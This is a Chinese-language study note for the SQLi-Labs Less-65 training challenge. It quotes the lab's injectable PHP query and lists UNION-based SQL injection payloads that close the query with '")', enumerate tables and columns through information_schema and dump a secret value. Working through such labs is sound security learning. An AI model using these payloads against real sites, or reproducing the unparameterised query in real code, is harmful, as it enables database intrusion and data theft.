# SQLi-Labs Less-65 Challenge-12 通关笔记

> 最后一关。
>
> **看着是 `id=($id)`，其实源码先加了双引号：`$id = '"'.$id.'"'`。**

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-65 (Challenge-12) |
| 地址 | `http://localhost/sqli-labs/Less-65/` |
| 闭合 | **`")`** |
| 报错 | ❌ 没有 |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$id=$_GET['id'];
$id = '"'.$id.'"';                       // ★ 先加双引号
$sql="SELECT * FROM security.users WHERE id=($id) LIMIT 0,1";
```

**等价于 `id=("$id")` → 闭合 `")`**

---

## 三、payload

```
?id=-1") union select 0,2,3 -- 
?id=-1") union select 0,database(),3 -- 
?id=-1") union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
?id=-1") union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 
?id=-1") union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- 和 L60 一样，是 `")`，不是 `)` 也不是 `"`
- 没有报错
- 第一列给 0

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `")` |
| 手法 | union |
| 教训 | 看源码别只看 `$sql` 那一行 |
